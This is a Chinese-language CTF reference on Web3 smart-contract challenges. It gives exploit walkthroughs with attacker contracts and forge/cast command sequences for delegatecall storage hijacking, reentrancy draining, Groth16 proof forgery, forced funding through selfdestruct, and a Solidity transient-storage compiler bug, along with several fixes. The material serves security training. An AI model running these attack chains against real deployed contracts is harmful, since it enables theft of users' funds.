# CTF Web - Web3 / 区块链挑战

## 目录
- [挑战基础设施模式](#challenge-infrastructure-pattern)
  - [认证实现（Python）](#auth-implementation-python)
- [EIP-1967 代理模式利用](#eip-1967-proxy-pattern-exploitation)
- [ABI Coder v1 vs v2 - 脏地址绕过](#abi-coder-v1-vs-v2---dirty-address-bypass)
- [Solidity CBOR 元数据剥离以绕过 Codehash](#solidity-cbor-metadata-stripping-for-codehash-bypass)
- [非标准 ABI Calldata 编码](#non-standard-abi-calldata-encoding)
- [Solidity bytes32 字符串编码](#solidity-bytes32-string-encoding)
- [完整漏洞利用流程（House of Illusions）](#complete-exploit-flow-house-of-illusions)
- [Delegatecall 存储上下文滥用（EHAX 2026）](#delegatecall-storage-context-abuse-ehax-2026)
- [Groth16 证明伪造用于区块链治理（DiceCTF 2026）](#groth16-proof-forgery-for-blockchain-governance-dicectf-2026)
- [Phantom Market 取消解析 + 强制注资（DiceCTF 2026）](#phantom-market-unresolve--force-funding-dicectf-2026)
- [Solidity 瞬态存储清理辅助函数冲突（Solidity 0.8.28-0.8.33）](#solidity-transient-storage-clearing-helper-collision-solidity-0828-0833)
- [重入攻击 - DAO 模式（DefCamp 2017）](#reentrancy-attack---dao-pattern-defcamp-2017)
- [签名与随机性弱点](#signature-and-randomness-weaknesses)
- [Web3 CTF 技巧](#web3-ctf-tips)

---

## 挑战基础设施模式

1. **认证**：GET `/api/auth/nonce` → 用 `personal_sign` 签名 → POST `/api/auth/login`
2. **实例创建**：在链上调用 `factory.createInstance()`（需要 testnet ETH）
3. **利用**：与部署的实例合约交互
4. **检查**：GET `/api/challenges/check-solution` → 如果 `isSolved()` 为 true 则返回 flag

### 认证实现（Python）
```python
from eth_account import Account
from eth_account.messages import encode_defunct
import requests

acct = Account.from_key(PRIVATE_KEY)
s = requests.Session()
nonce = s.get(f'{BASE}/api/auth/nonce').json()['nonce']
msg = encode_defunct(text=nonce)
sig = acct.sign_message(msg)
r = s.post(f'{BASE}/api/auth/login', json={
    'signedNonce': '0x' + sig.signature.hex(),
    'nonce': nonce,
    'account': acct.address.lower()  # Challenge-specific: this server expected lowercase
})
s.cookies.set('token', r.json()['token'])
```

**关键说明：**
- 某些 CTF 服务器期望小写地址（而非 EIP-55 checksum 格式）——检查前端 JS 确认。这并非普遍要求；其他挑战可能需要 checksum 格式
- Bundle.js 包含链 ID、合约地址和认证流程细节
- 使用 `cast`（Foundry）进行链上交互：`cast call`、`cast send`、`cast storage`

---

## EIP-1967 代理模式利用

**存储槽：**
```text
Implementation: keccak256("eip1967.proxy.implementation") - 1
Admin:          keccak256("eip1967.proxy.admin") - 1
```

```bash
cast storage $PROXY 0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc  # impl
cast storage $PROXY 0xb53127684a568b3173ae13b9f8a6016e243e63b6e8ee1178d6a717850b5d6103  # admin
```

**关键洞察**：代理将调用委托给 implementation，但存储位于 proxy 上。delegatecall 中的 `address(this)` = proxy 地址。

---

## ABI Coder v1 vs v2 - 脏地址绕过

Solidity 0.8.x 默认使用 ABI coder v2，它会校验 `address` 参数的高 12 字节为零。使用 `pragma abicoder v1` 则没有校验。

**模式（House of Illusions）：**
1. 合约需要包含脏字节的 address，但使用 `address` 类型
2. ABI coder v2 以空的 revert 数据（`"0x"`）拒绝
3. 使用 `pragma abicoder v1` 部署 → 不同的字节码，无校验
4. 通过 proxy 的升级函数替换 implementation

**检测：** 调用以空数据（`"0x"`）revert = ABI coder v2 校验。

---

## Solidity CBOR 元数据剥离以绕过 Codehash

Proxy 检查 `keccak256(strippedCode) == ALLOWED_CODEHASH`，其中元数据已被剥离。

```python
code = bytes.fromhex(bytecode[2:])
meta_len = int.from_bytes(code[-2:], 'big')
stripped = code[:len(code) - meta_len - 2]
codehash = keccak256(stripped)
```

---

## 非标准 ABI Calldata 编码

**重叠的 calldata：** 当合约强制 `msg.data.length == 100` 但参数为 `(address, bytes)` 时：
```text
Standard: 4 + 32(addr) + 32(offset=0x40) + 32(len) + 32(data) = 132 bytes
Crafted:  4 + 32(dirty_addr) + 32(offset=0x20) + 32(sigil_data) = 100 bytes
```
偏移 `0x20` 同时承担双重作用：偏移指针 AND bytes 长度。

---

## Solidity bytes32 字符串编码

`bytes32("0xAnan or Tensai?")` 以零填充、左对齐的方式存储 ASCII：
```text
0x3078416e616e206f722054656e7361693f000000000000000000000000000000
```

---

## 完整漏洞利用流程（House of Illusions）

```bash
export PATH="$PATH:$HOME/.foundry/bin"
RPC="https://ethereum-sepolia-rpc.publicnode.com"

forge create src/IllusionHouse.sol:IllusionHouse --private-key $KEY --rpc-url $RPC --broadcast
cast send $PROXY "reframe(address)" $NEW_IMPL --private-key $KEY --rpc-url $RPC
cast send $PROXY $CRAFTED_CALLDATA --private-key $KEY --rpc-url $RPC
cast send $PROXY "appointCurator(address)" $MY_ADDR --private-key $KEY --rpc-url $RPC
cast call $FACTORY "isSolved(address)(bool)" $MY_ADDR --rpc-url $RPC
```

---

## Delegatecall 存储上下文滥用（EHAX 2026）

**模式（Heist v1）：** Vault 合约带有 `execute()`，它对治理合约执行 `delegatecall`。`setGovernance()` **没有访问控制**。

**存储布局意识：** `delegatecall` 在调用者的存储上下文中运行被调用者的代码。如果 vault 具有：
- Slot 0：`paused` (bool) + `fee` (uint248) — 打包
- Slot 1：`admin` (address)
- Slot 2：`governance` (address)

在委托合约中写入 slot 0/1 会修改 vault 的 `paused` 和 `admin`。

**攻击链：**
1. 部署与 vault 存储布局匹配的攻击者合约
2. `setGovernance(attacker_address)` —— 无访问控制
3. `execute(abi.encodeWithSignature("attack(address)", player))` —— delegatecall
4. 攻击者的 `attack()` 将 `paused=false` 写入 slot 0，将 `admin=player` 写入 slot 1
5. `withdraw()` —— 现在以 admin 身份获得授权，且 vault 已解除暂停

```solidity
contract Attacker {
    bool public paused;      // slot 0 (match vault layout)
    uint248 public fee;      // slot 0
    address public admin;    // slot 1
    address public governance; // slot 2

    function attack(address _newAdmin) public {
        paused = false;
        admin = _newAdmin;
    }
}
```

```bash
# Deploy attacker
forge create Attacker.sol:Attacker --rpc-url $RPC --private-key $KEY
# Hijack governance
cast send $VAULT "setGovernance(address)" $ATTACKER --rpc-url $RPC --private-key $KEY
# Execute delegatecall
CALLDATA=$(cast calldata "attack(address)" $PLAYER)
cast send $VAULT "execute(bytes)" $CALLDATA --rpc-url $RPC --private-key $KEY
# Drain
cast send $VAULT "withdraw()" --rpc-url $RPC --private-key $KEY
```

**关键洞察**：始终检查 `setGovernance()` / `setImplementation()` / 升级函数是否有访问控制。未受保护的治理 setter + delegatecall = 完全存储控制。

---

## Groth16 证明伪造用于区块链治理（DiceCTF 2026）

**模式（Housing Crisis）：** 由 Groth16 ZK 证明保护的 DAO 治理。两个 ZK 特有的漏洞：

**损坏的 trusted setup（delta == gamma）：** 可以轻易伪造任意证明：
```python
from py_ecc.bn128 import G1, G2, multiply, add, neg

# When vk_delta_2 == vk_gamma_2, set:
forged_A = vk_alpha1
forged_B = vk_beta2
forged_C = neg(vk_x)  # negate the public input accumulator
# This verifies for ANY public inputs
```

**证明重放（未约束的 nullifier）：** DAO 从不追踪已使用的 `proposalNullifierHash` 值。从 setup 合约的部署交易中提取一个有效证明，并为每个提案重放它。

**在 Web3 挑战中何时检查：**
1. 比较 `vk_delta_2` 和 `vk_gamma_2` —— 如果相等，Groth16 可被轻易攻破
2. 检查验证者合约是否追踪证明 nullifier
3. 在部署/setup 交易中寻找有效证明

---

## Phantom Market 取消解析 + 强制注资（DiceCTF 2026）

**模式（Housing Crisis）：** 带 DAO 治理的预测市场。三个漏洞组合耗尽市场资金。

**漏洞 1 — Phantom market 下注：**
`bet()` 检查 `marketResolution[market] == 0`，但不检查市场是否正式存在（没有 `market < nextMarketIndex` 检查）。对 phantom market ID（超出 `nextMarketIndex`）下注。

**漏洞 2 — 取消解析时的状态持久化：**
当 `createMarket()` 之后到达该 phantom market ID 时，它写入 `marketResolution[id] = 0`。这实际上“取消解析”了该市场，但旧的 `totalYesBet`/`totalNoBet` 值仍然保留，从而可以实现第二次兑现。

**漏洞 3 — 通过 selfdestruct 强制注资：**
```solidity
// EIP-6780: selfdestruct in constructor sends ETH even to contracts without receive()
contract ForceSend {
    constructor(address payable target) payable {
        selfdestruct(target);  // Forces ETH into DAO
    }
}
// Deploy: new ForceSend{value: amount}(dao_address)
```

**耗尽循环：**
1. 用 `2*marketBalance` wei 强制给 DAO 注资
2. Helper1 对 phantom market N 下注 1 wei NO
3. DAO 通过 delegatecall 提案下注 `2*marketBalance` YES
4. 将市场解析为 NO → Helper1 兑现（对市场而言净零，但 `totalYesBet` 仍保留）
5. `createMarket()` 到达 N → 写入 `marketResolution[N]=0`（取消解析）
6. Helper2 下注 1 wei NO → 解析为 NO → Helper2 兑现 = `1 + totalYesBet/2 = 1 + marketBalance`

**关键数学：** 赔付 = `helperBet + helperBet * totalYesBet / totalNoBet = 1 + 1 * 2*mBal / 2 = 1 + mBal`。市场原有 `mBal + 1`，支付 `1 + mBal` → 余额 = 0。

**注意事项：**
- **EVM `.call` 在余额不足时会静默失败** —— 调整 DAO 下注规模，使赔付 ≤ 市场余额
- **ethers.js BigInt：** 比较时使用 `!== 0n` 而非 `!== 0`
- **EIP-6780 selfdestruct：** 必须在 constructor 中（而非运行时）才能在同一交易内删除合约，但 ETH 转账在两种情况下都有效

**何时检查：** 预测市场 / 下注合约 —— 始终测试：能否对不存在的 market ID 下注？市场创建是否会重置解析状态而不清零下注总额？

---

## Solidity 瞬态存储清理辅助函数冲突（Solidity 0.8.28-0.8.33）

**受影响：** Solidity 0.8.28 至 0.8.33，仅 IR pipeline（`--via-ir` 标志）。在 0.8.34 中修复。

**根因：** IR pipeline 会为 `delete` 操作生成 Yul 辅助函数。辅助函数的名称由值类型推导，但**省略了存储位置**（持久化 vs 瞬态）。当合约对同一类型的持久化变量和瞬态变量都使用 `delete` 时，会生成同名的辅助函数。谁先编译就决定了实现——另一方使用**错误的 opcode**（`sstore` 而非 `tstore`，或反之）。

**易受攻击的模式：**
```solidity
contract Vulnerable {
    address public owner;                    // persistent, slot 0
    mapping(uint256 => address) public m;    // persistent
    address transient _lock;                 // transient

    function guarded() external {
        require(_lock == address(0), "locked");
        _lock = msg.sender;
        // BUG: delete _lock uses sstore (persistent) instead of tstore
        // This writes zero to slot 0, overwriting owner!
        delete _lock;
    }
}
```

**两个利用方向：**
1. **瞬态 `delete` 使用 `sstore`：** 覆盖持久化存储（slot 0 = owner/访问控制变量）。瞬态变量仍保持已设置状态，重入锁被破坏
2. **持久化 `delete` 使用 `tstore`：** 授权/mapping 无法被撤销。`tstore` 写入会在交易结束时被丢弃

**通过数组清理产生的跨类型冲突：** 数组的 `.pop()`、`delete []` 以及缩容操作以 slot 为粒度使用 `uint256` 辅助函数进行清理。`bool[]` 的清理会与 `delete uint256 transient _temp` 冲突。

**检测：**
```bash
# Compare Yul output — if storage_set_to_zero_ calls change to
# transient_storage_set_to_zero_ in 0.8.34, the contract was affected
solc --via-ir --ir Contract.sol > yul_output.txt
```

**工作绕过：** 将 `delete _lock` 替换为 `_lock = address(0)` —— 直接赋零会走正确的 opcode 路径。

**关键洞察**：该 bug 需要同时满足三个条件：使用 `--via-ir` 编译、对瞬态变量执行 `delete`、同一编译单元中存在同类型持久化变量的 `delete`。编译器不会产生任何警告，错误的存储操作也不会 revert —— 它们会静默破坏状态。

---

## 重入攻击 - DAO 模式（DefCamp 2017）

**模式：** `withdraw()` 函数在更新发送者余额之前通过 `msg.sender.call.value(amount)()` 发送 ETH。恶意合约的 fallback 函数会递归重新调用 `withdraw()`，在余额被清零之前耗尽资金。

```solidity
// Vulnerable contract:
contract VulnerableBank {
    mapping(address => uint) public balances;

    function deposit() public payable {
        balances[msg.sender] += msg.value;
    }

    function withdraw() public {
        uint amount = balances[msg.sender];
        require(amount > 0);
        // BUG: sends ETH before updating state
        (bool success,) = msg.sender.call{value: amount}("");
        require(success);
        balances[msg.sender] = 0;   // too late — attacker re-entered before this line
    }
}
```

```solidity
// Attacker contract:
contract Attacker {
    VulnerableBank public target;
    uint public count;

    constructor(address _target) {
        target = VulnerableBank(_target);
    }

    function attack() external payable {
        target.deposit{value: msg.value}();
        target.withdraw();
    }

    // Fallback: re-enters withdraw() while balance hasn't been zeroed yet
    receive() external payable {
        if (count < 10 && address(target).balance >= msg.value) {
            count++;
            target.withdraw();   // re-entrant call
        }
    }
}
```

```python
# Deploy and trigger via web3.py / Foundry:
# forge create Attacker --constructor-args $VULNERABLE_ADDR --rpc-url $RPC --private-key $KEY
# cast send $ATTACKER "attack()" --value 1ether --rpc-url $RPC --private-key $KEY
```

**修复模式：**
```solidity
// Option 1: Checks-Effects-Interactions (zero balance BEFORE sending)
function withdraw() public {
    uint amount = balances[msg.sender];
    require(amount > 0);
    balances[msg.sender] = 0;           // effect first
    (bool success,) = msg.sender.call{value: amount}("");
    require(success);
}

// Option 2: Use transfer() — gas-limited to 2300 (not enough for re-entry)
payable(msg.sender).transfer(amount);

// Option 3: ReentrancyGuard (OpenZeppelin)
```

**关键洞察**：在状态更新之前通过 `call.value()` 进行外部调用会导致重入——攻击者的 fallback 会在第一次调用完成之前重新进入易受攻击的函数。The DAO 黑客事件（2016）正是使用这种模式盗走了 6000 万美元。在进行外部调用之前，始终清零余额或使用互斥锁。

---

## 签名与随机性弱点

Solidity 合约经常使用 `ecrecover` 验证签名，并从链上状态派生随机性。常见的 CTF 陷阱：

**签名可延展性/重放：** `ecrecover` 接受同一签名的 low-`s` 和 high-`s` 两种形式，而且签名对任何它未绑定的消息都有效。将签名绑定到合约、签名者、nonce、链 ID 和过期时间（EIP-712），并追踪已使用的 nonce。

```solidity
bytes32 digest = keccak256(abi.encodePacked(nonce, msg.sender, amount));
address signer = ecrecover(digest, v, r, s);
require(signer == owner, "bad sig");
require(!used[nonce], "replay");
used[nonce] = true;
```

**可预测的随机性：** `block.timestamp`、`blockhash` 和 `block.prevrandao` 并非秘密，可能被矿工/验证者影响或提前知晓。切勿将它们用于抽奖或密钥生成；优先使用 VRF（例如 Chainlink）或带防抢先检查的 commit-reveal。

**ECDSA nonce 重用 / 部分 nonce：** 重用或有偏的 `k` 值会泄露私钥（见 [ctf-crypto/ecc-attacks.md](../ctf-crypto/ecc-attacks.md)）。链上签名中重复出现的 `r` 值可被立即破解。

**关键洞察**：Web3 的“密码学”漏洞通常是签名绑定和随机性质量问题，而不是密码算法本身被攻破 —— 先检查 `ecrecover` 的使用、nonce 追踪以及链上任何 RNG，再转向 `ctf-crypto/` 中的签名数学。

---
## Web3 CTF 技巧

- **Factory 模式：** 实例 = 每个玩家独立的合约。检查 `playerToInstance(address)` mapping。
- **Proxy fallback：** 所有未识别的调用都会通过 delegatecall 转到 implementation。
- **升级函数：** 检查它们是否有访问控制！许多挑战让这些函数保持开放。
- **delegatecall 中的 address(this)：** 始终指向 proxy，而非 implementation。
- **存储布局：** mapping 使用 `keccak256(abi.encode(key, slot))` 计算存储位置。
- **空 revert 数据（`0x`）：** 通常是 ABI 解码器校验失败。
- **合约 nonce：** 从 1 开始。Nonce = 1 表示没有创建子合约。
- **推导子合约地址：** `keccak256(rlp.encode([parent_address, nonce]))[-20:]`
- **Foundry 工具：** `cast call`（读取）、`cast send`（写入）、`cast storage`（原始 slot）、`forge create`（部署）
- **Sepolia 水龙头：** Google Cloud faucet（0.05 ETH）、Alchemy、QuickNode
